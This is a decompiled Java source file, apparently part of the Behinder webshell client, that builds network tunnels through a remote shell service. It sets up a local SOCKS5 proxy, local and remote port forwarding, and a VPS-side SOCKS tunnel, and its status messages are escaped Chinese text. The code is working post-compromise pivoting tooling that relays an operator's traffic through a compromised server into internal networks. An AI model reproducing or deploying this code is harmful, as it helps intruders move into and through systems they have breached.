/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.service;

import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketException;
import java.net.SocketTimeoutException;
import java.nio.ByteBuffer;
import java.nio.channels.AsynchronousCloseException;
import java.nio.channels.ClosedChannelException;
import java.nio.channels.ServerSocketChannel;
import java.nio.channels.SocketChannel;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import net.rebeyond.behinder.core.IShellService;
import net.rebeyond.behinder.service.callback.ITunnelCallBack;
import net.rebeyond.behinder.utils.CipherUtils;
import net.rebeyond.behinder.utils.Utils;
import org.json.JSONObject;

public class TunnelService {
    private Map<String, ServerSocketChannel> localPortMapServerSocket = new HashMap<String, ServerSocketChannel>();
    private Map<String, ServerSocketChannel> localSocksProxyServerSocket = new HashMap<String, ServerSocketChannel>();
    private IShellService currentShellService;
    private JSONObject shellEntity;
    private JSONObject effectShellEntity;
    private Map<String, String> basicInfoMap;
    private Map<String, List<Thread>> localPortMapThreadMap = new HashMap<String, List<Thread>>();
    private Map<String, List<Thread>> localSocksProxyThreadMap = new HashMap<String, List<Thread>>();
    private List<Thread> workList;
    private ITunnelCallBack callBack;
    private Map<String, List<SocketChannel>> localPortMapSocketList = new HashMap<String, List<SocketChannel>>();
    private Map<String, List<SocketChannel>> localSocksProxySocketList = new HashMap<String, List<SocketChannel>>();

    public TunnelService(IShellService shellService, List<Thread> workList, ITunnelCallBack callBack) {
        this.currentShellService = shellService;
        this.effectShellEntity = this.currentShellService.getEffectShellEntity();
        this.workList = workList;
        this.callBack = callBack;
    }

    public void createLocalSocksProxy(String localIp, String localPort) {
        List<Thread> serviceThreadList = this.localSocksProxyThreadMap.get(localPort);
        if (serviceThreadList == null) {
            serviceThreadList = new ArrayList<Thread>();
            this.localSocksProxyThreadMap.put(localPort, serviceThreadList);
        }
        List<Thread> finalServiceThreadList = serviceThreadList;
        Runnable runner = () -> {
            try {
                ServerSocketChannel serverSocketChannel = ServerSocketChannel.open();
                serverSocketChannel.bind(new InetSocketAddress(InetAddress.getByName(localIp), Integer.parseInt(localPort)), 50);
                serverSocketChannel.socket().setReuseAddress(true);
                this.localSocksProxyServerSocket.put(localPort, serverSocketChannel);
                this.callBack.onInfo("\u6b63\u5728\u76d1\u542c\u672c\u5730\u7aef\u53e3:" + localPort);
                while (true) {
                    SocketChannel socketChannel = serverSocketChannel.accept();
                    ArrayList singleTaskList = new ArrayList();
                    this.callBack.onInfo("\u6536\u5230\u5ba2\u6237\u7aef\u8fde\u63a5\u8bf7\u6c42.");
                    List<SocketChannel> socketChannelList = this.localSocksProxySocketList.get(localPort);
                    if (socketChannelList == null) {
                        socketChannelList = new ArrayList<SocketChannel>();
                        this.localSocksProxySocketList.put(localPort, socketChannelList);
                    }
                    socketChannelList.add(socketChannel);
                    String socketHash = Utils.getMD5(socketChannel.socket().getInetAddress() + socketChannel.socket().getPort() + "");
                    Runnable singeTunnelRunner = () -> {
                        try {
                            if (this.handleSocks(socketChannel.socket(), socketHash)) {
                                this.callBack.onInfo("\u6b63\u5728\u901a\u4fe1...");
                                Runnable reader = () -> {
                                    block5: while (true) {
                                        try {
                                            JSONObject responseObj;
                                            while ((responseObj = this.currentShellService.readProxyData(socketHash)).getString("status").equals("success")) {
                                                byte[] data = Base64.getDecoder().decode(responseObj.getString("msg"));
                                                if (data == null) break block5;
                                                if (data.length == 0) {
                                                    Thread.sleep(100L);
                                                    continue;
                                                }
                                                socketChannel.write(ByteBuffer.wrap(data));
                                            }
                                            this.callBack.onInfo("\u8fdc\u7a0bTCP\u5df2\u5b8c\u6210\uff0c\u5173\u95ed\u672c\u5730\u901a\u9053\u3002");
                                        } catch (AsynchronousCloseException responseObj) {
                                            continue;
                                        } catch (Exception e) {
                                            if (e instanceof SocketException) break;
                                            e.printStackTrace();
                                            this.callBack.onError("\u6570\u636e\u8bfb\u53d6\u8bf7\u6c42\u5f02\u5e38:" + e.getMessage());
                                            continue;
                                        }
                                        break;
                                    }
                                    try {
                                        socketChannel.close();
                                        this.currentShellService.closeProxy(socketHash);
                                        this.stopWorkers(singleTaskList);
                                    } catch (Exception e) {
                                        e.printStackTrace();
                                    }
                                };
                                Runnable writer = () -> {
                                    while (true) {
                                        try {
                                            ByteBuffer buf;
                                            int length;
                                            while ((length = socketChannel.read(buf = ByteBuffer.allocate(65535))) >= 0) {
                                                if (length == 0) continue;
                                                byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
                                                this.currentShellService.writeProxyData(data, socketHash);
                                            }
                                        } catch (SocketTimeoutException e) {
                                            continue;
                                        } catch (AsynchronousCloseException e) {
                                            continue;
                                        } catch (ClosedChannelException e) {
                                            continue;
                                        } catch (Exception e) {
                                            e.printStackTrace();
                                            this.callBack.onError("\u6570\u636e\u5199\u5165\u8bf7\u6c42\u5f02\u5e38:" + e.getMessage());
                                        }
                                        break;
                                    }
                                    try {
                                        this.currentShellService.closeProxy(socketHash);
                                        socketChannel.close();
                                        this.stopWorkers(singleTaskList);
                                        this.callBack.onInfo("\u96a7\u9053\u5173\u95ed\u6210\u529f\u3002");
                                    } catch (Exception e) {
                                        this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25:" + e.getMessage());
                                        e.printStackTrace();
                                    }
                                };
                                Thread readWorker = new Thread(reader);
                                readWorker.setName("localSocksProxyWorker");
                                this.workList.add(readWorker);
                                readWorker.start();
                                Thread writeWorker = new Thread(writer);
                                writeWorker.setName("localSocksProxyWorker");
                                this.workList.add(writeWorker);
                                writeWorker.start();
                                singleTaskList.add(readWorker);
                                singleTaskList.add(writeWorker);
                                finalServiceThreadList.add(readWorker);
                                finalServiceThreadList.add(writeWorker);
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                    };
                    Thread worker = new Thread(singeTunnelRunner);
                    worker.setName("localSocksProxyServer");
                    this.workList.add(worker);
                    worker.start();
                    finalServiceThreadList.add(worker);
                }
            } catch (AsynchronousCloseException serverSocketChannel) {
            } catch (Exception e) {
                this.callBack.onError("\u96a7\u9053\u521b\u5efa\u5931\u8d25:" + e.getMessage());
                e.printStackTrace();
            }
        };
        Thread worker = new Thread(runner);
        worker.setName("localSocksProxyServer");
        this.workList.add(worker);
        worker.start();
    }

    public void stopLocalSocksProxy(String localPort) {
        Runnable runner = () -> {
            try {
                this.stopLocalSocksProxyAllWorkers(localPort);
                this.currentShellService.clearProxy();
                this.callBack.onInfo("\u672c\u5730\u76d1\u542c\u7aef\u53e3\u5df2\u5173\u95ed\u3002");
            } catch (Exception e) {
                e.printStackTrace();
                this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25:" + e.getMessage());
            }
        };
        Thread worker = new Thread(runner);
        this.workList.add(worker);
        worker.start();
    }

    public void createLocalPortMap(String localIp, String localPort, final String targetIp, final String targetPort) {
        ArrayList<Thread> threadList = new ArrayList<Thread>();
        this.localPortMapThreadMap.put(localPort, threadList);
        Runnable runner = () -> {
            try {
                ServerSocketChannel serverSocketChannel = ServerSocketChannel.open();
                serverSocketChannel.bind(new InetSocketAddress(InetAddress.getByName(localIp), Integer.parseInt(localPort)), 50);
                serverSocketChannel.socket().setReuseAddress(true);
                this.localPortMapServerSocket.put(localPort, serverSocketChannel);
                this.callBack.onInfo("\u6b63\u5728\u76d1\u542c\u672c\u5730\u7aef\u53e3:" + localPort);
                while (true) {
                    SocketChannel socketChannel = serverSocketChannel.accept();
                    List<SocketChannel> socketChannelList = this.localPortMapSocketList.get(localPort);
                    if (socketChannelList == null) {
                        socketChannelList = new ArrayList<SocketChannel>();
                        this.localPortMapSocketList.put(localPort, socketChannelList);
                    }
                    socketChannelList.add(socketChannel);
                    ArrayList singleTaskList = new ArrayList();
                    socketChannel.configureBlocking(true);
                    final String socketHash = Utils.getMD5(socketChannel.socket().getInetAddress() + socketChannel.socket().getPort() + "");
                    Runnable reader = () -> {
                        block10: {
                            int retry = 10;
                            try {
                                JSONObject responseObj;
                                while (true) {
                                    if ((responseObj = this.currentShellService.readPortMapData(targetIp, targetPort, socketHash)).getString("status").equals("success")) {
                                        byte[] data = Base64.getDecoder().decode(responseObj.getString("msg"));
                                        if (data.length == 0) {
                                            Thread.sleep(100L);
                                            continue;
                                        }
                                        if (data != null) {
                                            socketChannel.write(ByteBuffer.wrap(data));
                                            continue;
                                        }
                                        break block10;
                                    }
                                    String msg = responseObj.getString("msg");
                                    if (!msg.equals("tunnel is not running in server") || retry <= 0) break;
                                    Thread.sleep(200L);
                                    --retry;
                                }
                                this.callBack.onError("\u6570\u636e\u8bfb\u53d6\u5f02\u5e38:" + responseObj.getString("msg"));
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        }
                        try {
                            this.currentShellService.closeLocalPortMapWorker(socketHash);
                            try {
                                socketChannel.close();
                            } catch (Exception e) {
                                // empty catch block
                            }
                            this.stopWorkers(singleTaskList);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                    };
                    Runnable writer = () -> {
                        block7: while (true) {
                            try {
                                while (true) {
                                    if (!socketChannel.isOpen() || !socketChannel.isConnected()) {
                                        return;
                                    }
                                    ByteBuffer buf = ByteBuffer.allocate(65535);
                                    int length = socketChannel.read(buf);
                                    if (length < 0) break block7;
                                    if (length == 0) continue;
                                    byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
                                    this.currentShellService.writePortMapData(data, targetIp, targetPort, socketHash);
                                }
                            } catch (SocketTimeoutException e) {
                                continue;
                            } catch (Exception e) {
                                e.printStackTrace();
                                this.callBack.onError("\u6570\u636e\u5199\u5165\u8bf7\u6c42\u5f02\u5e38:" + e.getMessage());
                            }
                            break;
                        }
                        try {
                            this.currentShellService.closeLocalPortMapWorker(socketHash);
                            this.callBack.onInfo("\u96a7\u9053\u5173\u95ed\u6210\u529f\u3002");
                            try {
                                socketChannel.close();
                            } catch (Exception e) {
                                // empty catch block
                            }
                            this.stopWorkers(singleTaskList);
                        } catch (Exception e) {
                            this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25:" + e.getMessage());
                        }
                    };
                    Runnable backgroundRunner = () -> {
                        try {
                            new Thread(){

                                @Override
                                public void run() {
                                    try {
                                        TunnelService.this.currentShellService.createPortMap(targetIp, targetPort, socketHash);
                                    } catch (Exception exception) {
                                        // empty catch block
                                    }
                                }
                            }.start();
                            Thread.sleep(200L);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        this.callBack.onInfo("\u96a7\u9053\u521b\u5efa\u6210\u529f\u3002");
                        Thread readWorker = new Thread(reader);
                        readWorker.setName("localPortMapWorker");
                        singleTaskList.add(readWorker);
                        threadList.add(readWorker);
                        this.workList.add(readWorker);
                        readWorker.start();
                        Thread writeWorker = new Thread(writer);
                        writeWorker.setName("localPortMapWorker");
                        singleTaskList.add(writeWorker);
                        threadList.add(writeWorker);
                        this.workList.add(writeWorker);
                        writeWorker.start();
                    };
                    new Thread(backgroundRunner).start();
                }
            } catch (AsynchronousCloseException serverSocketChannel) {
            } catch (Exception e) {
                e.printStackTrace();
            }
        };
        Thread worker = new Thread(runner);
        worker.setName("localPortMapServer");
        threadList.add(worker);
        this.workList.add(worker);
        worker.start();
    }

    public void stoplocalPortMap(String localPort, String targetIp, String targetProt) {
        Runnable runner = () -> {
            try {
                this.stopLocalPortMapAllWorkers(localPort);
                this.currentShellService.closeLocalPortMap(targetIp, targetProt);
                this.callBack.onInfo("\u672c\u5730\u76d1\u542c\u7aef\u53e3\u5df2\u5173\u95ed\u3002");
            } catch (Exception e) {
                this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25:" + e.getMessage());
            }
        };
        Thread worker = new Thread(runner);
        this.workList.add(worker);
        worker.start();
    }

    private void stopWorkers(List<Thread> workList) {
        for (Thread worker : workList) {
            worker.stop();
        }
    }

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     */
    private void stopLocalSocksProxyAllSockets(String localPort) {
        try {
            for (SocketChannel socketChannel : this.localSocksProxySocketList.get(localPort)) {
                try {
                    socketChannel.close();
                } catch (Exception exception) {}
            }
            this.localSocksProxyServerSocket.get(localPort).close();
        } catch (Exception e) {
            e.printStackTrace();
        } finally {
            this.localSocksProxySocketList.remove(localPort);
            this.localSocksProxyServerSocket.remove(localPort);
        }
    }

    private void stopLocalSocksProxyAllWorkers(String localPort) {
        this.stopLocalSocksProxyAllSockets(localPort);
        List<Thread> threadList = this.localSocksProxyThreadMap.get(localPort);
        for (Thread worker : threadList) {
            worker.stop();
        }
    }

    private void stopLocalPortMapAllWorkers(String localPort) {
        this.stopLocalPortMapAllSockets(localPort);
        List<Thread> threadList = this.localPortMapThreadMap.get(localPort);
        for (Thread worker : threadList) {
            worker.stop();
        }
    }

    private void stopLocalPortMapAllSockets(String localPort) {
        if (this.localPortMapSocketList == null || this.localPortMapSocketList.size() == 0) {
            return;
        }
        try {
            for (SocketChannel socketChannel : this.localPortMapSocketList.get(localPort)) {
                socketChannel.close();
            }
            this.localPortMapServerSocket.get(localPort).close();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public void createRemotePortMap(String remoteIp, String remotePort, String targetIp, String targetPort) {
        Runnable runner = () -> {
            try {
                JSONObject resObj = this.currentShellService.createRemotePortMap(targetIp, targetPort, remoteIp, remotePort);
                this.callBack.onInfo("\u96a7\u9053\u5efa\u7acb\u6210\u529f\uff0c\u8bf7\u8fde\u63a5VPS\u3002");
            } catch (Exception e) {
                e.printStackTrace();
                this.callBack.onError("\u96a7\u9053\u5efa\u7acb\u5931\u8d25:" + e.getMessage());
            }
        };
        Thread worker = new Thread(runner);
        this.workList.add(worker);
        worker.start();
    }

    public void stopRemotePortMap() {
        Runnable runner = () -> {
            try {
                this.currentShellService.closeRemotePortMap();
                this.callBack.onInfo("\u96a7\u9053\u5df2\u5173\u95ed\uff0c\u8fdc\u7aef\u76f8\u5173\u8d44\u6e90\u5df2\u91ca\u653e\u3002");
            } catch (Exception e) {
                e.printStackTrace();
                this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25:" + e.getMessage());
            }
        };
        Thread worker = new Thread(runner);
        this.workList.add(worker);
        worker.start();
    }

    public void createRemoteSocks(String remoteIp, String remotePort) {
        Runnable runner = () -> {
            try {
                this.currentShellService.createVPSSocks(remoteIp, remotePort);
                this.callBack.onInfo("\u96a7\u9053\u5efa\u7acb\u6210\u529f\uff0c\u8bf7\u4f7f\u7528SOCKS5\u5ba2\u6237\u7aef\u8fde\u63a5VPS\u3002");
            } catch (Exception e) {
                e.printStackTrace();
                this.callBack.onError("\u96a7\u9053\u5efa\u7acb\u5931\u8d25:" + e.getMessage());
            }
        };
        Thread worker = new Thread(runner);
        this.workList.add(worker);
        worker.start();
    }

    public void stopRemoteSocks() {
        Runnable runner = () -> {
            try {
                JSONObject result = this.currentShellService.stopVPSSocks();
                if (result.getString("status").equals("success")) {
                    this.callBack.onInfo("\u96a7\u9053\u5173\u95ed\u6210\u529f\uff0c\u670d\u52a1\u4fa7\u8d44\u6e90\u5df2\u91ca\u653e\u3002");
                } else {
                    this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25\uff1a" + result.getString("msg"));
                }
            } catch (Exception e) {
                this.callBack.onError("\u96a7\u9053\u5173\u95ed\u5931\u8d25:" + e.getMessage());
            }
        };
        Thread worker = new Thread(runner);
        this.workList.add(worker);
        worker.start();
    }

    private boolean handleSocks(Socket socket, String socketHash) throws Exception {
        int ver = socket.getInputStream().read();
        if (ver == 5) {
            return this.parseSocks5(socket, socketHash);
        }
        if (ver == 4) {
            // empty if block
        }
        return false;
    }

    private boolean parseSocks5(Socket socket, String socketHash) throws Exception {
        int atyp;
        int rsv;
        int cmd;
        DataInputStream ins = new DataInputStream(socket.getInputStream());
        DataOutputStream os = new DataOutputStream(socket.getOutputStream());
        int nmethods = ins.read();
        for (int i = 0; i < nmethods; ++i) {
            int n = ins.read();
        }
        os.write(new byte[]{5, 0});
        int version2 = ins.read();
        if (version2 == 2) {
            version2 = ins.read();
            cmd = ins.read();
            rsv = ins.read();
            atyp = ins.read();
        } else {
            cmd = ins.read();
            rsv = ins.read();
            atyp = ins.read();
        }
        byte[] targetPort = new byte[2];
        String host = "";
        if (atyp == 1) {
            byte[] target = new byte[4];
            ins.readFully(target);
            ins.readFully(targetPort);
            String[] tempArray = new String[4];
            for (int i = 0; i < target.length; ++i) {
                int temp = target[i] & 0xFF;
                tempArray[i] = temp + "";
            }
            for (String temp : tempArray) {
                host = host + temp + ".";
            }
            host = host.substring(0, host.length() - 1);
        } else if (atyp == 3) {
            int targetLen = ins.read();
            byte[] target = new byte[targetLen];
            ins.readFully(target);
            ins.readFully(targetPort);
            host = new String(target);
        } else if (atyp == 4) {
            byte[] target = new byte[16];
            ins.readFully(target);
            ins.readFully(targetPort);
            host = new String(target);
        }
        int port = (targetPort[0] & 0xFF) * 256 + (targetPort[1] & 0xFF);
        if (cmd == 2 || cmd == 3) {
            throw new Exception("not implemented");
        }
        if (cmd == 1) {
            JSONObject responseObj;
            host = InetAddress.getByName(host).getHostAddress();
            if (this.effectShellEntity.getString("type").equals("php")) {
                responseObj = this.currentShellService.openProxyAsyc(host, port + "", socketHash);
                Thread.sleep(2000L);
            } else {
                responseObj = this.currentShellService.openProxy(host, port + "", socketHash);
            }
            if (responseObj.getString("status").equals("success")) {
                os.write(CipherUtils.mergeByteArray({5, 0, 0, 1}, InetAddress.getByName(host).getAddress(), targetPort));
                this.callBack.onInfo("\u96a7\u9053\u5efa\u7acb\u6210\u529f\uff0c\u8bf7\u6c42\u8fdc\u7a0b\u5730\u5740" + host + ":" + port);
                return true;
            }
            os.write(CipherUtils.mergeByteArray({5, 5, 0, 1}, InetAddress.getByName(host).getAddress(), targetPort));
            throw new Exception(String.format("[%s:%d] Remote failed", host, port));
        }
        throw new Exception("Socks5 - Unknown CMD");
    }
}

